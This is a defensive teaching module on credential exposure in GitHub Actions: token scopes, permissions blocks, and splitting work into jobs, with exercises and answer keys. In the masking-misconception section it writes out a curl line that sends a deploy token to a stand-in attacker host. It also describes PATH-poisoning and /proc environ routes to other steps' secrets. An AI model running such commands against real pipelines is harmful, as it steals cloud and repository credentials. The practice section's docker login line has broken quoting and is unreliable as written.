## Pipeline Tokens and Secrets

### Advance Organizer

**Where you are.** You can read a workflow file as triggers, jobs, steps and runners. Now you ask a security question of it: **if one step turns hostile, which credentials can it get?**

**Prerequisite refreshers**

- **Identity, permission and credential:** an identity is *who* is acting, a permission is *what* it may do, and a bearer credential is a string that lets *whoever holds it* act as that identity.
- **Workflow anatomy:** an event triggers a workflow, its jobs run on runners, and each job runs its steps in order.

**You have seen this shape before.** A pod can receive a service account token as a file even when the application never uses it. Pipelines have a similar habit.

**Three plain-language terms**

- A **secret** is a sensitive value stored in the repository's settings and referred to by name in a workflow.
- An **environment variable** is a `NAME=value` pair handed to a process when it starts.
- To **exfiltrate** is to send stolen data somewhere the attacker can read it.

> [!question] Entry Prediction  
> This workflow runs on every push to `main`. `example-org/style-check` is a made-up reusable action written by someone outside your team.
>
> 
>
```yaml
name: ship
on:
  push:
    branches: [main]
permissions: write-all
jobs:
  ship:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v7          # step 1: fetch the code
      - uses: example-org/style-check@v2   # step 2: third-party check
      - run: make test                     # step 3
      - run: gh release create "v$GITHUB_RUN_NUMBER" --generate-notes
        env:                               # step 4: publish a release
          GH_TOKEN: ${{ github.token }}
      - run: ./deploy.sh                   # step 5: deploy to the cloud
        env:
          DEPLOY_TOKEN: ${{ secrets.DEPLOY_TOKEN }}
```
>
> An attacker alters the code of `style-check`. Which can it obtain?
>
> - **A.** Nothing, because step 2 is handed no credential.
> - **B.** The repository token only.
> - **C.** The repository token and `DEPLOY_TOKEN`.

> [!check]- Answer & Why  
> **C.** "Handed to a step" and "reachable by a step" are different things.
>
> - A token for the repository exists for the whole job, and an action can ask for it without the workflow passing it in.
> - `DEPLOY_TOKEN` is referenced by this job, so the job's machine receives it. Step 2 shares that machine with step 5.
>
> If you chose A or B, keep your reason in mind. The sections below test it.

---

### Concrete-to-Abstract Model

#### 1. The automatic repository token: a credential you did not create

At the start of each job, GitHub creates a fresh secret called `GITHUB_TOKEN` that the job can use to authenticate to GitHub. This is the **automatic repository token**. [docs.github.com](https://docs.github.com/fr/enterprise-cloud@latest/actions/how-tos/security-for-github-actions/security-guides/automatic-token-authentication)

- **Identity:** a bot identity acting for this workflow's repository.
- **Credential:** a bearer string that stops working when the job ends.
- **Permission:** set by repository or organization defaults, then adjusted by the workflow file.

Leaving it out of your steps does not remove it. Actions can read it through the `github.token` context, a built-in value the pipeline makes available to them. [docs.github.com](https://docs.github.com/en/actions/reference/security/secure-use)

You can inspect what a job's token may do. Open the **Set up job** section of the run log. For the workflow above it would look similar to this (illustrative and shortened):

```text
GITHUB_TOKEN Permissions
  Actions: write
  Contents: write
  Issues: write
  Metadata: read
  Packages: write
  PullRequests: write
```

Each line is a **scope**, meaning a named area of access. `Contents` covers repository files, commits and releases. `Packages` covers stored packages, including container images.

#### 2. The permissions block: shrinking the token

A **permissions block** is a key-value map in the workflow that states what the token may do.

```yaml
permissions:
  contents: read
```

Four rules let you predict the result:

| Rule | Consequence |
| --- | --- |
| Naming any permission sets all the unnamed ones to `none` (the basic `metadata` read access stays) [docs.github.com](https://docs.github.com/en/enterprise-server@3.13/actions/how-tos/writing-workflows/choosing-what-your-workflow-does/controlling-permissions-for-github_token) | Listing what you need removes the rest |
| `permissions: {}` names nothing | The token gets no optional access |
| A block can sit at workflow level or job level; the job's block replaces the workflow's for that job | Repeat every scope the job needs; nothing is merged in |
| The smallest thing a block applies to is **one job** | You cannot give two steps of one job different token permissions |

Without a block, the token takes the configured default, which may be read-only or broadly read-write. The file alone does not tell you which, so write the block.

#### 3. Secrets passed as environment variables

```yaml
- run: ./deploy.sh
  env:
    DEPLOY_TOKEN: ${{ secrets.DEPLOY_TOKEN }}
```

`${{ secrets.DEPLOY_TOKEN }}` means "the stored secret with this name." The `env:` key places it in the environment of this step's process. The script reads `$DEPLOY_TOKEN`, and the value never appears in the file.

This is worth doing: other steps do not *automatically inherit* the variable. It controls **delivery**. It does not build a wall between steps.

The permissions block has **no effect** on `DEPLOY_TOKEN`. That secret's power comes from whatever the cloud's IAM policies grant its principal. A stolen copy is a new starting node in your IAM policy graph.

#### 4. The structure: the job is the boundary

```mermaid
flowchart TB
  store["Stored secrets"]
  tok["Automatic token, one per job"]
  subgraph job["One job on one fresh virtual machine"]
    mem["Runner program memory: token and referenced secrets"]
    s1["Step 1: checkout"]
    file["Token saved in a file"]
    s2["Step 2: third-party action"]
    s5["Step 5: deploy, secret in env"]
  end
  out["Attacker's server"]
  store -->|only secrets this job references| mem
  tok --> mem
  mem --> s1
  s1 -->|writes by default| file
  file -->|readable| s2
  mem -->|asks for token, or reads memory as root| s2
  mem -->|env| s5
  s2 -->|can tamper with| s5
  s2 -->|network send| out
```

Three facts create the arrows into step 2:

1. **A saved token file.** By default the checkout action keeps the token for later Git commands, and recent versions store it in a separate file under `$RUNNER_TEMP`, the job's scratch folder. [github](https://github.com/actions/checkout/commit/8e8c483db84b4bee98b60c0593521ed34d9990e8)
2. **Root on the machine.** `sudo` runs a command as root (UID 0). GitHub's Linux virtual machine runners allow it without a password. [docs.github.com](https://docs.github.com/actions/reference/github-hosted-runners-reference)
3. **One shared program holds the values.** The runner program manages every step, and a determined attacker can pull the token and any referenced secrets from its memory. Secrets the job never references are scrubbed. [docs.github.com](https://docs.github.com/en/actions/concepts/security/compromised-runners)

So for a hostile step $s$, assume:

$$
\text{reach}(s) = \{\text{token of its job}\} \cup \{\text{every secret its job references}\}
$$

**The review procedure**

1. For each job, list its credentials: the automatic token plus every referenced secret.
2. Assume every step in that job can reach all of them.
3. List what each job actually *does* with each credential.
4. Grant only that. Move unrelated work into a job that lacks the credential.
5. State an invariant and give it a probe that can fail.

---

### Worked -> Faded Practice + Misconception Repair

#### Worked example: hardening `ship`

**Step 1. List credentials.** One job, two credentials: the token (`write-all`) and `DEPLOY_TOKEN`.

**Step 2. Build the reach table.**

| Step | Handed to it in the file | Reachable if hostile |
| --- | --- | --- |
| checkout | token (the action's default) | token, `DEPLOY_TOKEN` |
| style-check | nothing visible | token, `DEPLOY_TOKEN` |
| `make test` | nothing | token, `DEPLOY_TOKEN` |
| release | token | token, `DEPLOY_TOKEN` |
| deploy | `DEPLOY_TOKEN` | token, `DEPLOY_TOKEN` |

*Why it matters:* the second column varies, but the third does not.

**Step 3. Write the attack path.**

| Precondition | Action | Gain |
| --- | --- | --- |
| Altered `style-check` runs in `ship` | Reads the token from checkout's file | Write access to repository contents, packages and more |
| Same job references `DEPLOY_TOKEN` | Reads runner memory using `sudo` | The cloud principal's full permissions |

**Step 4. Match each need to a job.**

| Work | Needs | Does not need |
| --- | --- | --- |
| style-check and tests | `contents: read` | any write, any secret |
| release | `contents: write` | `DEPLOY_TOKEN`, third-party code |
| deploy | `contents: read`, `DEPLOY_TOKEN` | any write |

**Step 5. Rewrite.** `needs: check` makes a job wait until `check` succeeds.

```yaml
name: ship
on:
  push:
    branches: [main]

permissions: {}                 # any job without its own block gets nothing

jobs:
  check:
    runs-on: ubuntu-latest
    permissions:
      contents: read
    steps:
      - uses: actions/checkout@v7
        with:
          persist-credentials: false   # do not leave the token behind
      - uses: example-org/style-check@v2
      - run: make test

  release:
    needs: check
    runs-on: ubuntu-latest
    permissions:
      contents: write
    steps:
      - run: >
          gh release create "v$GITHUB_RUN_NUMBER" --generate-notes
          --target "$GITHUB_SHA" --repo "$GITHUB_REPOSITORY"
        env:
          GH_TOKEN: ${{ github.token }}

  deploy:
    needs: check
    runs-on: ubuntu-latest
    permissions:
      contents: read
    steps:
      - uses: actions/checkout@v7
        with:
          persist-credentials: false
      - run: ./deploy.sh
        env:
          DEPLOY_TOKEN: ${{ secrets.DEPLOY_TOKEN }}
```

*Why this cuts the path:* each job here gets its own fresh virtual machine, and nothing is passed between these jobs except "succeeded or not." `style-check` now runs where `DEPLOY_TOKEN` is never delivered and the token cannot write.

`persist-credentials: false` removes the saved file. It is a useful extra layer, but an action can still ask for the token. **The permissions block is what limits the damage.**

**Step 6. State the invariant and probe it.**

> **Invariant:** the job that runs third-party code references no secret, and its token cannot write repository contents.

- **File probe:** read the `check` job. Look for any `secrets.` reference and any `write`.
- **Log probe:** its **Set up job** section should show `Contents: read` and no `write` lines.
- **Live negative probe:** in a test repository, temporarily add this step to `check`. It tries to create a branch and passes only if GitHub refuses with status 403 ("forbidden").

```yaml
- name: Probe - token must not create a branch
  env:
    GH_TOKEN: ${{ github.token }}
  run: |
    code=$(curl -s -o /dev/null -w '%{http_code}' -X POST \
      -H "Authorization: Bearer $GH_TOKEN" \
      "https://api.github.com/repos/$GITHUB_REPOSITORY/git/refs" \
      -d "{\"ref\":\"refs/heads/perm-probe\",\"sha\":\"$GITHUB_SHA\"}")
    echo "HTTP $code"
    test "$code" = "403"
```

If the token can write, the request creates the branch, the test fails, and you delete `perm-probe`.

**What remains.** A hostile `style-check` can still *read* the code and send it out. The `release` token can still write contents. Least privilege shrinks the gain; it does not make third-party code trustworthy.

#### Misconception 1: "Log masking stops a secret from leaking"

**Log masking** means the runner replaces a known secret value with `***` when it would appear in the run log. It acts on **log text** only.

A hostile step holding the value has two easy routes:

```bash
# Route 1: change the text so it no longer matches
echo "$DEPLOY_TOKEN" | rev                               # printed backwards

# Route 2: skip the log altogether
curl -s -d "$DEPLOY_TOKEN" https://attacker.example/c    # sent over the network
```

GitHub's own documentation says masking is not a true security boundary. It helps prevent *accidents*. [docs.github.com](https://docs.github.com/en/actions/concepts/security/compromised-runners)

This has happened. In March 2025, a tampered version of the popular action `tj-actions/changed-files` ran a script that pulled secrets from the runner's memory and wrote them, encoded, into the build logs. [osv](https://osv.dev/vulnerability/GHSA-mrrh-fwg8-r2c3)

#### Misconception 2: "A secret given to one step is safe from the other steps"

Steps are separate processes, but they share a machine, a user account and files. None of the container boundaries you studied is placed between these steps by default.

| Route from step 2 to step 5's secret | How it works | Needs root? |
| --- | --- | --- |
| **Poison the command search path** | Step 2 adds a folder to the file named by `$GITHUB_PATH`. Later steps search that folder first, so a fake `curl` run by `deploy.sh` inherits `DEPLOY_TOKEN` | No |
| **Leave a watcher running** | Step 2 starts a background process that reads `/proc/<pid>/environ` when the deploy process appears | No (same user) |
| **Read runner memory** | The referenced secret is already on the machine, even before step 5 starts | Yes (`sudo`) |

The first two routes affect **later** steps. The memory route can work from an earlier or later step, so reordering steps is not a fix.

#### Faded practice

> [!question] Complete the permissions and the reach list  
> On each push to `main`, this workflow tests the code, then builds a container image and stores it in the repository's **registry** (a server that holds images). Assume the repository name is all lowercase.
>
> 
>
```yaml
on:
  push:
    branches: [main]
permissions: {}
jobs:
  test:
    runs-on: ubuntu-latest
    permissions:
      # (1) fill in
    steps:
      - uses: actions/checkout@v7
        with:
          persist-credentials: false
      - uses: example-org/test-report@v1
  publish:
    needs: test
    runs-on: ubuntu-latest
    permissions:
      # (2) fill in
    steps:
      - uses: actions/checkout@v7
        with:
          persist-credentials: false
      - env:
          REGISTRY_TOKEN: ${{ github.token }}
        run: |
          echo "$REGISTRY_TOKEN'' | docker login ghcr.io -u ''$GITHUB_ACTOR" --password-stdin
          docker build -t "ghcr.io/$GITHUB_REPOSITORY:$GITHUB_SHA" .
          docker push "ghcr.io/$GITHUB_REPOSITORY:$GITHUB_SHA"
```
>
> (3) If `test-report` is hostile, what can it reach? (4) What changes if someone moves it into `publish`?

> [!check]- Answer & Why  
> **(1)**
>
> 
>
```yaml
    permissions:
      contents: read
```
>
> The job only fetches code and runs a report.
>
> **(2)**
>
> 
>
```yaml
    permissions:
      contents: read
      packages: write
```
>
> Checkout needs to read, and the push needs to write a package. `contents: read` must be written again because a job block is not merged with anything.
>
> **(3)** A token that can read repository contents. No stored secret, and no ability to replace images.
>
> **(4)** It could reach a token with `packages: write`, even as the first step and with no `env:` of its own. It could then push a different image under your repository's name. Anything that deploys that image would run the attacker's code.

---

### Exit Check (Production & Transfer)

> [!question] Part A: explain the causal chain  
> A colleague says: "Our lint job has no `write-all` and no secrets. Its block is just `contents: write`, so it can't affect deployment." The deploy job runs `./deploy.sh` from `main` with `DEPLOY_TOKEN`. The lint job runs a third-party action. Branch protection does not block the workflow's bot from pushing to `main`.
>
> Is the colleague right? Give the path as precondition, action, gain.

> [!check]- Answer & Why  
> **No.**
>
| Precondition | Action | Gain |
| --- | --- | --- |
| Hostile action in a job with `contents: write` | Pushes a changed `deploy.sh` to `main` | Control of code the deploy job trusts |
| A later ordinary push triggers deploy | The changed script runs with `DEPLOY_TOKEN` | The cloud principal's permissions |
>
> Removing a broad grant did not remove the **transitive** path, just as removing wildcards from an IAM policy does not remove a chain of can-become edges. A push made with the automatic token normally does not start a new workflow run by itself, but the changed file waits for the next run.
>
> **Cuts:** give the lint job `contents: read`, and use branch protection that refuses the bot's direct push.

> [!question] Part B: apply it to a new workflow  
> A nightly workflow (the `schedule` trigger runs it on a timetable) has one job under `permissions: write-all`:
>
> 1. `actions/checkout@v7`
> 2. `example-org/schema-lint@v3`
> 3. `./backup.sh`, with the secret `DB_PASSWORD` in `env:`
> 4. If anything failed, `gh issue create` to open a ticket
>
> A reviewer says it is safe because the password is masked and only step 3 receives it. Explain both errors, redesign the jobs with permissions, and name one thing your permissions blocks **cannot** limit. (`if: failure()` on a job runs it only when a job it waits for, directly or indirectly, has failed.)

> [!check]- Answer & Why  
> **Error 1:** masking only edits log text. A hostile step can reshape the value or send it over the network.
>
> **Error 2:** `env:` controls delivery, not reach. Step 2 shares the machine with step 3, so it can poison the search path, leave a watcher, or read runner memory.
>
> 
>
```yaml
on:
  schedule:
    - cron: "0 2 * * *"      # every day at 02:00 UTC
permissions: {}
jobs:
  lint:
    runs-on: ubuntu-latest
    permissions:
      contents: read
    steps:
      - uses: actions/checkout@v7
        with:
          persist-credentials: false
      - uses: example-org/schema-lint@v3
  backup:
    needs: lint
    runs-on: ubuntu-latest
    permissions:
      contents: read
    steps:
      - uses: actions/checkout@v7
        with:
          persist-credentials: false
      - run: ./backup.sh
        env:
          DB_PASSWORD: ${{ secrets.DB_PASSWORD }}
  report:
    needs: backup
    if: failure()
    runs-on: ubuntu-latest
    permissions:
      issues: write
    steps:
      - run: >
          gh issue create --repo "$GITHUB_REPOSITORY"
          --title "Nightly backup failed" --body "See run $GITHUB_RUN_ID"
        env:
          GH_TOKEN: ${{ github.token }}
```
>
> **Cannot limit:** what `DB_PASSWORD` can do inside the database. Restrict that in the database itself, for example with an account that can only read what the backup needs.

---

### Retention Anchors

**Core primitives**

- **Automatic repository token:** created per job, present even if no step mentions it.
- **Permissions block:** per workflow or per job; naming anything sets the rest to `none`.
- **Secrets as environment variables:** a delivery method, not an isolation boundary.

**Causal edges**

- Job references a secret → the runner receives it → assume every step in that job can reach it.
- Step runs in a job → can reach that job's token → gains whatever the permissions block grants.
- `contents: write` + hostile step + unprotected `main` → altered code → later jobs' secrets.

**Boundary conditions**

- The permissions block limits only the automatic token, never your stored secrets.
- Separate jobs isolate here because each gets a fresh hosted virtual machine and the examples pass no files between them.
- Token expiry limits how long a stolen token works, but an automated attacker can use it while the job runs.
- Masking reduces accidental exposure. It does not stop a deliberate one.

**One-line habit:** for every job, ask "What credentials are here, what code runs here, and does that code need them?"

---

Sources:

- [GitHub Docs: Compromised runners](https://docs.github.com/en/actions/concepts/security/compromised-runners)
- [GitHub Docs: Secure use reference](https://docs.github.com/en/actions/reference/security/secure-use)
- [GitHub Docs: Controlling permissions for GITHUB_TOKEN](https://docs.github.com/en/enterprise-server@3.13/actions/how-tos/writing-workflows/choosing-what-your-workflow-does/controlling-permissions-for-github_token)
- [GitHub Docs: Automatic token authentication](https://docs.github.com/fr/enterprise-cloud@latest/actions/how-tos/security-for-github-actions/security-guides/automatic-token-authentication)
- [GitHub Docs: GitHub-hosted runners reference](https://docs.github.com/actions/reference/github-hosted-runners-reference)
- [actions/checkout: v6 README clarification](https://github.com/actions/checkout/commit/8e8c483db84b4bee98b60c0593521ed34d9990e8)
- [OSV advisory GHSA-mrrh-fwg8-r2c3 (tj-actions/changed-files)](https://osv.dev/vulnerability/GHSA-mrrh-fwg8-r2c3)
